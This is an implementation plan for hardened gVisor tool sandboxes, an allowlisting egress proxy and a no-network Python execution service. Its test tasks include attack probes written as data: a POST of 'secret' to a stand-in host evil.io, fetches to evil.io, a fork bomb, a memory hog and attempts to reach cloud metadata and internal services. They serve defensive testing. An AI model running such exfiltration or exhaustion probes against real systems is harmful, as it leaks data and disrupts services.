# M4 Sandboxes Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Warden-mode tools run only in hardened per-run gVisor sandboxes started by a separate sandbox manager, egress goes only through a Go allowlisting proxy, `pyexec` runs code per call with no network, and the compose network is split so only the gateway reaches the internet.

**Architecture:** A new Go service `sandboxmgr` (same Go module as the firewall, `firewall/cmd/sandboxmgr`) is the only holder of the Docker socket; it talks to Docker through the official Go SDK (`github.com/docker/docker/client`, user decision), checks pins in its own narrow DB role, and creates a per-(run, server) internal network. The firewall's MCP client asks the manager for a sandbox endpoint instead of a fixed URL. A new Go service `egress` (`firewall/cmd/egress`) is the only route out of `tool-egress` sandboxes; it asks the firewall to authorize each sandbox and reports every attempt to the firewall, which writes `egress_events` and halts on a block.

**Tech Stack:** Go 1.25 (pgx, go-redis, MCP go-sdk, stdlib net/http), Docker Go SDK (`github.com/docker/docker/client`) over `/var/run/docker.sock`, gVisor `runsc` in Colima, Python 3.12 (tool servers, pyexec runner), dbmate migrations, docker compose.

**Spec:** `docs/superpowers/specs/2026-12-16-m4-sandboxes-design.md` (approved), extending `docs/superpowers/specs/2026-12-14-warden-design.md` §6.5–6.6 and `docs/spec.md` §16.

## Global Constraints

- Profiles (spec §16.1): `tool-readonly` runsc, network none except its run network, read-only root, tmpfs `/tmp` 64 MB, 0.5 CPU, 256 MB, 64 pids, 10 s, per run. `tool-egress` runsc, via egress proxy, read-only root, tmpfs, 0.5 CPU, 512 MB, 128 pids, 30 s, per run. `code-exec` runsc, network none, read-only root, tmpfs `/work` 256 MB, inputs read-only at `/in`, 1 CPU, 1 GB, 64 pids, 60 s, per call.
- Every sandbox: non-root user, `CapDrop: ["ALL"]`, `SecurityOpt: ["no-new-privileges"]`, default seccomp, no Docker socket, no host mounts (bind mounts forbidden), `Privileged: false`, image referenced by pinned `sha256:` image ID.
- Requests to the manager never carry Docker flags; the profile row decides everything.
- Manager accepts only the service-JWT caller `firewall` (`auth.Verifier`, audience `sandboxmgr`).
- Manager DB role `warden_sandboxmgr`: SELECT on `tool_servers`, `sandbox_profiles`; SELECT, INSERT, UPDATE on `sandbox_executions`; nothing else.
- Runtime: manager refuses any runtime but `runsc` unless `WARDEN_DEV_ALLOW_RUNC=1`.
- Tool-server sandbox lifetime: destroyed at run end (firewall `CloseRun`) or after 15 min idle; orphans reaped at manager start.
- Sandbox start failure / manager down / runsc missing → call denied `SANDBOX_UNAVAILABLE`, infrastructure (does not count toward halt).
- Egress block → `EGRESS_BLOCKED` security event, run halted, all its sandboxes destroyed. Proxy always denies private, loopback, link-local and `169.254.169.254` destinations unless the allowlist entry names that exact host.
- pyexec image: Python 3.12 stdlib + pandas, numpy, matplotlib; outputs labelled with the join of input labels (integrity min, confidentiality max, readers intersection).
- Baseline mode (C0) and its compose `tools-*` containers on `toolnet` stay unchanged; warden mode never calls them.
- LangSmith tracing off in the stack (`LANGSMITH_TRACING=false` for api).
- Commits: conventional messages, no Co-Authored-By. Go code passes `make lint`; CI never needs runsc, Claude or Ollama.

## Review Focus

1. A request naming a server whose `tool_servers.image_digest` does not match a local image → manager refuses (`IMAGE_NOT_PINNED`), never pulls. Test in Task 2.
2. Two runs calling the same server concurrently get different containers and networks; one run's sandbox cannot resolve or reach the other's. Test in Task 7 (live) and Task 2 (unit: distinct network names).
3. A proxy request to a hostname that resolves to a private address (DNS rebinding of an allowlisted name) is denied after the proxy's own resolution. Test in Task 4.
4. Run halted while a sandbox start is in flight → the started sandbox is deleted, not leaked. Test in Task 3.
5. pyexec writing a huge file to `/work/out` or printing unbounded stdout → output capped (stdout/stderr 1 MiB each, `/work/out` 10 files × 5 MiB), truncation flagged, call still returns. Test in Task 5.

---
### Task 1: Schema, profiles, annotations and pinned images

**Files:**
- Create: `db/migrations/20261219000001_m4_sandboxes.sql`
- Modify: `firewall/internal/registry/annotations.go` (new fields), `firewall/internal/registry/registry.go` (write `image_digest`, `sandbox_profile_id`, `egress_allowlist` on sync)
- Modify: `tools/annotations/*.yaml` (add `image`, `profile`, `egress_allowlist`)
- Create: `scripts/pin_images.sh`; Modify: `Makefile` (`images` target)
- Test: `firewall/internal/registry/annotations_test.go`, `firewall/internal/registry/registry_integration_test.go`

**Interfaces:**
- Produces: table columns `tool_servers.egress_allowlist JSONB NOT NULL DEFAULT '[]'`; `sandbox_executions` new nullable columns `run_id TEXT`, `server TEXT`, `network TEXT`, `proxy_secret_hash BYTEA`, `last_used_at TIMESTAMPTZ`; `sandbox_executions.tool_call_id` becomes nullable (a tool-server sandbox serves many calls). Profile rows `tool-readonly`, `tool-egress`, `code-exec` with the Global Constraints values (`tool-default` kept for baseline/legacy rows). DB role `warden_sandboxmgr` (LOGIN, password from `WARDEN_SANDBOXMGR_DB_PASSWORD`, created by the migration with a placeholder password that `make up` resets via `ALTER ROLE`).
- Produces: `ServerAnnotation` fields `Image string \`yaml:"image"\``, `Profile string \`yaml:"profile"\``, `EgressAllowlist []string \`yaml:"egress_allowlist"\`` (entries `host:port`). Validation: `profile` ∈ {`tool-readonly`,`tool-egress`,`code-exec`}; `egress_allowlist` non-empty iff profile is `tool-egress`; each entry `host:port`, port 1–65535.
- Produces: `make images` builds `warden-tools:m4` (tools/Dockerfile) and `warden-pyexec:m4` (Task 5) on the Colima daemon and writes their `sha256:` IDs into `tool_servers.image_digest` for every server (via `docker inspect --format '{{.Id}}'` + `psql UPDATE`).
- Profile assignment: `docs`, `calendar`, `hr`, `weather`, `banking` → `tool-readonly`; `mail`, `slack`, `github`, `web` → `tool-egress` with allowlists `mail.acme.test:8100`, `slack.acme.test:8100`, `github.acme.test:8100`, `web.acme.test:8100` respectively.

- [ ] **Step 1: Write failing tests** — `TestAnnotationProfileValidation` (table: unknown profile → error; `tool-egress` with empty allowlist → error; `tool-readonly` with allowlist → error; `host` without port → error; valid mail annotation → ok) and `TestSyncWritesSandboxFields` (integration: after sync, `tool_servers` row for mail has `sandbox_profile_id='tool-egress'` and `egress_allowlist='["mail.acme.test:8100"]'`).
- [ ] **Step 2: Run** `cd firewall && go test ./internal/registry/ -run TestAnnotationProfileValidation` → FAIL (unknown field).
- [ ] **Step 3: Write the migration** (up + down) and the annotation fields/validation; sync writes the three columns.
- [ ] **Step 4: Add `scripts/pin_images.sh` and `make images`**; run `DOCKER_CONTEXT=colima make migrate images` and check `psql -c "SELECT name, image_digest FROM tool_servers"` shows `sha256:` IDs for all servers.
- [ ] **Step 5: Run** `cd firewall && go test ./internal/registry/ && go test -tags integration ./internal/registry/` → PASS.
- [ ] **Step 6: Commit** `feat(m4): sandbox profiles, allowlists and pinned tool images`

### Task 2: Sandbox manager service

**Files:**
- Create: `firewall/internal/sandbox/docker.go` (narrow `Docker` interface over the Docker Go SDK; the manager depends only on that interface), `firewall/internal/sandbox/manager.go` (lifecycle, pin check, hardening), `firewall/internal/sandbox/api.go` (HTTP handlers), `firewall/internal/sandbox/reaper.go`
- Create: `firewall/cmd/sandboxmgr/main.go`; Modify: `firewall/Dockerfile` (build both binaries), `docker-compose.yml` (service `sandboxmgr`)
- Test: `firewall/internal/sandbox/manager_test.go` (fake Docker), `firewall/internal/sandbox/manager_integration_test.go` (Postgres only, fake Docker)

**Interfaces:**
- Produces HTTP API (all require service JWT caller `firewall`, audience `sandboxmgr`):
  - `POST /v1/sandboxes` body `{"run_id":string,"server":string}` → `200 {"sandbox_id":string,"endpoint":"http://sbx-<sandbox_id>:8200/mcp","runtime":string}`. Idempotent per (run_id, server): returns the live one.
  - `DELETE /v1/runs/{run_id}` → destroys every sandbox and network of the run; `204`.
  - `POST /v1/exec` (Task 5 fills it in).
  - `GET /readyz` → `{"runtime":"runsc"|"runc","runsc_available":bool}`; 503 if the chosen runtime is unavailable.
  - Errors: `{"code":...}` with `IMAGE_NOT_PINNED` (409), `UNKNOWN_SERVER` (404), `RUNTIME_REFUSED` (503), `DOCKER_UNAVAILABLE` (503), `UNAUTHENTICATED` (401).
- Produces Go type `sandbox.Profile{ID, Runtime string; CPUMillicores, MemoryMB, PidsLimit, TimeoutMS int; NetworkMode string; ReadonlyRootfs, PerCall bool}` and `func HostConfig(p Profile) map[string]any` (the exact Docker HostConfig JSON; pure, unit-tested).
- Network per sandbox: name `wdn-<first 12 of sha256(run_id)>-<server>`, `Internal: true`, label `warden.run=<run_id>`. The manager connects to it: the sandbox (alias `sbx-<sandbox_id>`, unique per sandbox), the firewall container (found by label `com.docker.compose.service=firewall` in the same compose project), and either `mock-backend` (tool-readonly) or `egress` (tool-egress). All containers/networks it creates carry label `warden.managed=1`.
- Sandbox env: `WARDEN_SANDBOX_ID`; for `tool-egress` also `HTTP_PROXY`/`HTTPS_PROXY=http://<sandbox_id>:<secret>@egress:3128` and `WARDEN_BACKEND_URL=http://<server>.acme.test:8100`. The 32-byte random secret is never stored; `sandbox_executions.proxy_secret_hash = sha256(secret)`.
- Pin check: `tool_servers.image_digest` for `server` must exist and equal a local image ID (`ImageInspect` succeeds); otherwise `IMAGE_NOT_PINNED`. Never pulls.
- Reaper: every 60 s destroys sandboxes with `last_used_at` older than 15 min (firewall bumps it via `POST /v1/sandboxes` reuse); at start destroys every `warden.managed=1` container/network with no open `sandbox_executions` row, and closes open rows whose container is gone (`killed_reason='policy'`).
- Env: `WARDEN_SANDBOXMGR_DATABASE_URL`, `WARDEN_SERVICE_SECRET`, `WARDEN_DEV_ALLOW_RUNC`, `DOCKER_HOST` default `unix:///var/run/docker.sock`. Compose: `/var/run/docker.sock` mounted only here; networks `[core]`; no ports.

- [ ] **Step 1: Write failing unit tests:**
  - `TestHostConfigReadonly`: `HostConfig(tool-readonly)` has `ReadonlyRootfs:true`, `CapDrop:["ALL"]`, `SecurityOpt:["no-new-privileges"]`, `Privileged:false`, `Runtime:"runsc"`, `NanoCpus:500000000`, `Memory:268435456`, `PidsLimit:64`, `Tmpfs:{"/tmp":"size=64m,noexec,nosuid"}`, no `Binds`, no `Mounts` of type bind.
  - `TestRuntimeRefusedWithoutDevFlag`: profile runtime `runc`, env unset → `RUNTIME_REFUSED`; with `WARDEN_DEV_ALLOW_RUNC=1` → ok.
  - `TestCallerMustBeFirewall`: token for caller `api` → 401.
  - `TestUnpinnedImageRefused`: fake Docker returns 404 for the image → 409 `IMAGE_NOT_PINNED`, fake records zero create calls and zero pull calls.
  - `TestDistinctNetworksPerRun`: two run ids, same server → two different network names and container ids.
  - `TestCreateIdempotentPerRunServer`: two POSTs same (run, server) → one container.
  - `TestDeleteRunRemovesAll`: DELETE removes both containers and networks of that run only.
- [ ] **Step 2: Run** `cd firewall && go test ./internal/sandbox/` → FAIL (package missing).
- [ ] **Step 3: Implement** the package and `cmd/sandboxmgr`; the fake Docker is an in-memory implementation of the `Docker` interface in tests.
- [ ] **Step 4: Write `TestReaperIdleAndOrphans`** (integration, Postgres + fake Docker): a row with `last_used_at` 16 min old is destroyed; an orphan labelled container is removed at start.
- [ ] **Step 5: Run** `go test ./internal/sandbox/ && go test -tags integration ./internal/sandbox/` → PASS; `make lint` → 0 issues.
- [ ] **Step 6: Live smoke** `DOCKER_CONTEXT=colima make up` then `docker --context colima compose logs sandboxmgr | grep 'runtime=runsc'`.
- [ ] **Step 7: Commit** `feat(m4): sandbox manager service`

### Task 3: Firewall uses sandboxes

**Files:**
- Modify: `firewall/internal/mcpclient/mcpclient.go` (`TransportFunc` gains `runID`)
- Create: `firewall/internal/sandboxclient/client.go` (manager HTTP client + `TransportFunc`)
- Modify: `firewall/internal/registry/registry.go` (sync lists tools through a throwaway sandbox), `firewall/internal/pipeline/codes.go`, `halt.go`, `execute.go`, `persist.go`, `firewall/internal/health/health.go`, `firewall/cmd/firewall/main.go`, `docker-compose.yml` (firewall leaves `toolnet`)
- Test: `firewall/internal/sandboxclient/client_test.go`, `firewall/internal/mcpclient/mcpclient_test.go`, `firewall/internal/pipeline/execute_integration_test.go`, `halt_test.go`

**Interfaces:**
- Consumes: Task 2 HTTP API.
- Produces: `type TransportFunc func(ctx context.Context, runID, server string) (mcp.Transport, error)`; `Manager.Open(ctx, runID, server)`; `HTTPTransport(urls)` ignores `runID` (kept for tests/baseline tooling).
- Produces: `sandboxclient.Client{BaseURL string; Mint func() (string, error); HTTP *http.Client}` with `Acquire(ctx, runID, server string) (endpoint string, err error)`, `ReleaseRun(ctx, runID string) error`, `Ready(ctx) (runtime string, runscAvailable bool, err error)`, and `(*Client) Transport() mcpclient.TransportFunc`. Any manager error or connection failure wraps `ErrUnavailable`.
- Produces: code `CodeSandboxUnavailable = "SANDBOX_UNAVAILABLE"`, in `countsTowardHalt` as `false`. The execute path maps `errors.Is(err, sandboxclient.ErrUnavailable)` to it (tool call `failed`, like the other execution outcomes).
- `Pipeline.CloseRun` now also calls `ReleaseRun` (detached context, logged on error, retried once). Registry sync uses run id `sync-<uuid>` and releases it after listing.
- `/readyz` adds `"sandbox_runtime":"runsc"|"runc"|"unavailable"`; readiness fails when unavailable.
- Env: `WARDEN_SANDBOXMGR_URL` (default `http://sandboxmgr:8090`). Warden mode never dials an annotation `url`.

- [ ] **Step 1: Write failing tests:**
  - `TestTransportAcquiresPerRun` (sandboxclient, fake manager): two runs → two `POST /v1/sandboxes` with their run ids; transport endpoint equals the returned endpoint.
  - `TestManagerDownIsUnavailable`: closed server → `errors.Is(err, ErrUnavailable)`.
  - `TestSandboxUnavailableDoesNotCountTowardHalt` (halt_test): `CountsTowardHalt("SANDBOX_UNAVAILABLE") == false` and the hand-written list includes it.
  - `TestHaltReleasesSandboxes` (execute integration, fake manager): halting a run sends `DELETE /v1/runs/<id>`.
  - `TestHaltDuringAcquireReleases` (Review Focus 4): fake manager delays the POST; `CloseRun` runs meanwhile; after the POST returns, a `DELETE /v1/runs/<id>` is observed and no session is cached.
- [ ] **Step 2: Run** `cd firewall && go test ./internal/sandboxclient/ ./internal/pipeline/ -run 'Sandbox|Transport|Unavailable'` → FAIL.
- [ ] **Step 3: Implement**; update every `TransportFunc`/`Open` caller; wire `main.go`.
- [ ] **Step 4: Run** `go test ./... && go test -tags integration -race ./...` → PASS; `make lint`.
- [ ] **Step 5: Commit** `feat(m4): firewall executes tools in sandboxes`

### Task 4: Egress proxy and fake internet

**Files:**
- Create: `firewall/internal/egress/proxy.go`, `firewall/internal/egress/dial.go`, `firewall/cmd/egress/main.go`
- Create: `firewall/internal/api/egress.go` (firewall endpoints for the proxy)
- Create: `tools/warden_tools/fakeinet.py` (fake `evil.io` recorder) and `serve fakeinet` entry in `tools/warden_tools/__main__.py`
- Modify: `tools/warden_tools/servers/common.py` (backend URL from `WARDEN_BACKEND_URL`, default unchanged), `docker-compose.yml` (services `egress`, `evil-io`; network `fakenet`)
- Test: `firewall/internal/egress/proxy_test.go`, `firewall/internal/api/egress_integration_test.go`, `tools/tests/test_backend_url.py`

**Interfaces:**
- Proxy: listens `:3128`; HTTP forward and `CONNECT`. Auth: `Proxy-Authorization: Basic base64(sandbox_id:secret)`. Per request it calls firewall `POST /v1/egress/authorize {"sandbox_id","secret","host","port"}` → `{"allowed":bool,"allowlist":[...]}`; results cached 30 s per (sandbox_id, sha256(secret)) for the allowlist only, never for a deny. For CONNECT it reads the TLS ClientHello and requires SNI == requested host (no SNI → deny). It resolves DNS itself and dials the resolved IP; any resolved address in 10/8, 172.16/12, 192.168/16, 127/8, 169.254/16, ::1, fc00::/7, fe80::/10 is denied unless the allowlist entry's host is literally that host. Every attempt (allowed or not) is reported to `POST /v1/egress/events {"sandbox_id","host","port","allowed","bytes_out","reason"}`.
- Proxy service token: caller `egress`. Firewall endpoints accept only caller `egress`.
- Firewall: `authorize` checks `sha256(secret) == sandbox_executions.proxy_secret_hash` for an open row, and `host:port` ∈ that server's `tool_servers.egress_allowlist`. `events` inserts `egress_events`; when `allowed=false` it writes `security_events` kind `EGRESS_BLOCKED` with the run id and halts the run through the existing halt path (which releases sandboxes, Task 3). This replaces the design's Redis notification: the proxy reports straight to the firewall.
- Networks: `fakenet` (`internal: true`) holds `egress`, `mock-backend` (aliases `mail.acme.test`, `slack.acme.test`, `github.acme.test`, `web.acme.test`) and `evil-io` (alias `evil.io`, listens :80 and :8100, records request bodies to its log, returns 200). `egress` is also on `core` to reach the firewall.

- [ ] **Step 1: Write failing tests (proxy_test, fake firewall + local upstream):**
  - `TestAllowlistedHostPasses`: GET `http://web.acme.test:8100/x` with valid creds → upstream reached, event `allowed=true`.
  - `TestNonAllowlistedHostBlocked`: `evil.io:80` → 403, upstream not reached, event `allowed=false`.
  - `TestBadSecretRejected`: wrong secret → 407, no upstream dial.
  - `TestMetadataAddressAlwaysDenied`: allowlist `169.254.169.254:80` given as `meta.test:80` resolving to 169.254.169.254 → 403.
  - `TestRebindToPrivateDenied` (Review Focus 3): allowlisted `web.acme.test` resolving to `10.0.0.5` via the test resolver → 403.
  - `TestConnectSNIMismatchDenied`: CONNECT `web.acme.test:443` with ClientHello SNI `evil.io` → connection closed, event `allowed=false`.
- [ ] **Step 2: Write failing integration test** `TestEgressBlockHaltsRun`: POST events `allowed=false` for a running run's sandbox → run `status=halted`, `security_events` row `EGRESS_BLOCKED`, `egress_events` row.
- [ ] **Step 3: Run** → FAIL. **Implement.** Resolver is an injectable `func(ctx, host) ([]netip.Addr, error)` for tests.
- [ ] **Step 4: Python test** `test_backend_url_from_env`: with `WARDEN_BACKEND_URL=http://mail.acme.test:8100` the server's backend client uses it; unset → `http://mock-backend:8100`.
- [ ] **Step 5: Run** `cd firewall && go test ./internal/egress/ && go test -tags integration ./internal/api/ -run Egress`; `uv run pytest tools -q` → PASS; `make lint`.
- [ ] **Step 6: Commit** `feat(m4): egress proxy, fake internet and EGRESS_BLOCKED halt`

### Task 5: pyexec

**Files:**
- Create: `tools/pyexec/Dockerfile`, `tools/pyexec/runner.py` (entrypoint inside the sandbox), `tools/annotations/pyexec.yaml`
- Modify: `firewall/internal/sandbox/api.go`, `manager.go` (`POST /v1/exec`), `firewall/internal/sandboxclient/client.go` (`Exec`), `firewall/internal/registry/annotations.go` + `registry.go` (static definition for `executor: pyexec`), `firewall/internal/pipeline/execute.go` (pyexec branch), `scripts/pin_images.sh` (pyexec image)
- Test: `firewall/internal/sandbox/exec_test.go`, `firewall/internal/pipeline/pyexec_integration_test.go`, `tools/pyexec/test_runner.py`

**Interfaces:**
- Annotation `pyexec.yaml`: `server: pyexec`, `executor: pyexec`, `profile: code-exec`, `image: warden-pyexec`, `default_risk: high`, one tool `run` with risk `high`, sinks `[{param: code, kind: code}]`, and an inline `definition` (name, description, inputSchema `{"code": string ≤ 20000 chars, "inputs": array of value refs ≤ 8}`) that sync pins exactly like a `tools/list` result (same JCS hash, same review/approve flow).
- Manager `POST /v1/exec` body `{"run_id","call_id","code":string,"inputs":[{"name":string,"b64":string}]}` (≤ 32 MiB total) → `{"exit_code":int,"stdout_b64","stderr_b64","files":[{"name","b64"}],"truncated":bool,"killed_reason":""|"timeout"|"oom"|"pids"}`. It creates a fresh volume, fills `/in` with a short-lived helper container (same pyexec image, `network_mode: none`, hardened, its only mount is the new volume), then runs the code container with the volume read-only at `/in`, tmpfs `/work` 256 MB, `NetworkMode: none`, 1 CPU, 1 GB, 64 pids, 60 s wall clock; collects `/work/out` via `CopyFromContainer`, then removes containers and volume. Input bytes are never logged or written to the DB.
- Caps (Review Focus 5): stdout and stderr 1 MiB each, at most 10 files × 5 MiB in `/work/out`; excess dropped, `truncated: true`.
- `killed_reason`: wall clock exceeded → `timeout`; Docker `OOMKilled` → `oom`; exit with `pids.max` hit (runner reports `BlockingIOError`/`EAGAIN` on fork to stderr marker `WARDEN_PIDS_LIMIT`) → `pids`. Recorded in `sandbox_executions`.
- Firewall: for `executor: pyexec`, after an allow it reads each input value's content (purpose `extract`-free internal read; never sent to an LLM), streams them to `Exec`, stores stdout, stderr and each file as values labelled `values.Join(inputs)` (integrity min, confidentiality max, readers intersection) plus the planner-literal label of `code`; returns their value ids as the call output. A timeout maps to `SANDBOX_TIMEOUT` (existing code).

- [ ] **Step 1: Write failing tests:**
  - `TestExecHostConfig`: code container HostConfig has `NetworkMode:"none"`, `ReadonlyRootfs:true`, `Tmpfs:{"/work":"size=256m"}`, `NanoCpus:1000000000`, `Memory:1073741824`, `PidsLimit:64`, the volume mount `ReadOnly:true`, no bind mounts.
  - `TestExecCapsOutput`: fake Docker returns 3 MiB stdout and 12 files → stdout 1 MiB, 10 files, `truncated:true`.
  - `TestExecCleansUp`: after success and after timeout, fake Docker saw removal of both containers and the volume.
  - `TestPyexecOutputLabelsJoin` (integration, fake manager): inputs `{untrusted, confidential, readers [priya]}` and `{trusted, internal, readers [priya, alice]}` → output value `{untrusted, confidential, readers [priya]}`.
  - `test_runner_writes_outputs` (Python): runner executes code that writes `/work/out/a.txt` with `/in` inputs present.
- [ ] **Step 2: Run** → FAIL. **Implement.** The pyexec image: `python:3.12-slim` + pinned `pandas`, `numpy`, `matplotlib` (`MPLBACKEND=Agg`), user `pyexec` (uid 10001), entrypoint `python /opt/runner.py`.
- [ ] **Step 3: Run** `cd firewall && go test ./internal/sandbox/ && go test -tags integration ./internal/pipeline/ -run Pyexec`; `uv run pytest tools/pyexec -q` → PASS; `make lint`.
- [ ] **Step 4: Commit** `feat(m4): pyexec per-call code sandbox`

### Task 6: Network split, runtime guard, docs

**Files:**
- Modify: `docker-compose.yml`, `env.example`, `eval/agentdojo/warden_eval/` (runtime guard), `Makefile` (`up` runs `make images` and resets the manager DB password), `README.md`, `docs/runbooks/colima-runsc.md`
- Create: `docs/adr/0028-sandboxes-and-egress.md`; Modify: `docs/adr/0019-network-topology.md` (status → superseded by 0028)
- Test: `eval/agentdojo/tests/test_runtime_guard.py`, `scripts/check_topology.sh`

**Interfaces:**
- Compose: `core` gets `internal: true`. Rename network `egress` → `llm-egress`, attached only to `gateway`. `model-serving` on `core` plus `extra_hosts: ["host.lima.internal:host-gateway"]`. Firewall on `core` only. api env `LANGSMITH_TRACING: "false"`. Host ports (127.0.0.1) unchanged.
- Eval guard: `warden_eval.runtime.require_runsc(firewall_url) -> None` reads firewall `/readyz` `sandbox_runtime`; raises `RuntimeGuardError` unless `runsc`, or `runc` with `WARDEN_DEV_ALLOW_RUNC=1` (then results are marked `dev_runtime: true` and never published). Called before C3/C4/C5 live runs.
- `scripts/check_topology.sh` (live): from inside `firewall`, `api`, `model-serving` and a tool sandbox, `https://example.com` must fail; from `gateway` it must succeed; `model-serving` must reach `http://host.lima.internal:11434/api/version`.

- [ ] **Step 1: Write failing tests** `test_guard_refuses_runc`, `test_guard_allows_runc_with_dev_flag_and_marks_dev`, `test_guard_accepts_runsc`, `test_guard_refuses_unavailable`.
- [ ] **Step 2: Run** `uv run pytest eval/agentdojo/tests/test_runtime_guard.py` → FAIL. **Implement.**
- [ ] **Step 3: Change compose**, then `DOCKER_CONTEXT=colima make down up` and `scripts/check_topology.sh` → all lines `ok`. **If model-serving cannot reach host Ollama while only on the internal `core` network, stop and report BLOCKED with the output** (the fix changes the security topology and is a user decision).
- [ ] **Step 4: Docs:** ADR-0028 (manager owns the socket; per-run sandboxes; proxy reports to the firewall instead of Redis; pins by local image ID; pyexec data path; network split; LangSmith off), README M4 row ✅ and a short "Sandboxes" section, runbook `make images` note.
- [ ] **Step 5: Run** `make test && make lint` → PASS. **Commit** `feat(m4): internal core network, runtime guard, ADR-0028`

### Task 7: Live sandbox suite

**Files:**
- Create: `tests/sandbox/test_sandbox_suite.py` (pytest, marker `sandbox`), `tests/sandbox/probes/` (probe scripts run inside sandboxes)
- Modify: `Makefile` (`test-sandbox`), `pyproject.toml` (marker), `docs/runbooks/m4-local-testing.md` (new operator steps for the user)

**Interfaces:**
- Consumes: the live stack after `make up`; uses the firewall admin/service API to start runs and the manager through a test-only firewall route `POST /v1/debug/sandbox-probe` enabled only when `WARDEN_DEV_SANDBOX_PROBES=1` (compose default off; `make test-sandbox` sets it on a restarted firewall), which runs a probe command inside an existing run's sandbox via Docker exec through the manager.
- Expected results are the design's Acceptance list.

- [ ] **Step 1: Write the suite** (each test asserts the stated outcome):
  - `test_tool_sandbox_no_internet`: probe `curl https://example.com` → fails.
  - `test_tool_sandbox_no_metadata`: `169.254.169.254` → fails.
  - `test_tool_sandbox_no_host`: `host.lima.internal:11434` → fails.
  - `test_tool_sandbox_no_core`: `postgres:5432`, `redis:6379`, `gateway:4000` → fail.
  - `test_runs_isolated` (Review Focus 2): run A's sandbox cannot resolve or reach run B's `tool-mail`.
  - `test_pyexec_evil_post_fails_and_logged`: `requests.post("https://evil.io", data="secret")` → exception in stderr, evil-io log has no body, `sandbox_executions` row closed.
  - `test_egress_block_halts_run`: mail sandbox fetches `http://evil.io/` via proxy → `egress_events.allowed=false`, run `halted`, `EGRESS_BLOCKED` event, run's containers gone.
  - `test_fork_bomb_pids`, `test_memory_hog_oom`, `test_infinite_loop_timeout`: `killed_reason` `pids`, `oom`, `timeout`.
  - `test_write_outside_tmpfs_fails_nonroot_nocaps`: write `/etc/x` fails; `id -u` ≠ 0; `CapEff` all zero.
  - `test_manager_refusals`: unpinned image, caller `api`, extra field `{"privileged":true}` ignored/refused.
  - `test_cleanup_after_run_and_idle`: after run end no `warden.run=<id>` containers; idle reaper verified with `WARDEN_SANDBOX_IDLE=30s` override.
  - `test_runtime_is_runsc`: firewall `/readyz` `sandbox_runtime == "runsc"`.
- [ ] **Step 2: Run** `DOCKER_CONTEXT=colima make test-sandbox` → all pass. Also `make test-live` (M3 live tests) still pass through sandboxes, and `make demo-a1` completes with no evil.io mail.
- [ ] **Step 3: Write `docs/runbooks/m4-local-testing.md`**: `make images`, `make up`, `make test-sandbox`, `make demo-a1`, how to read `egress_events` and `sandbox_executions`, how to enable `WARDEN_DEV_ALLOW_RUNC` (dev only).
- [ ] **Step 4: Commit** `test(m4): live sandbox suite and operator runbook`
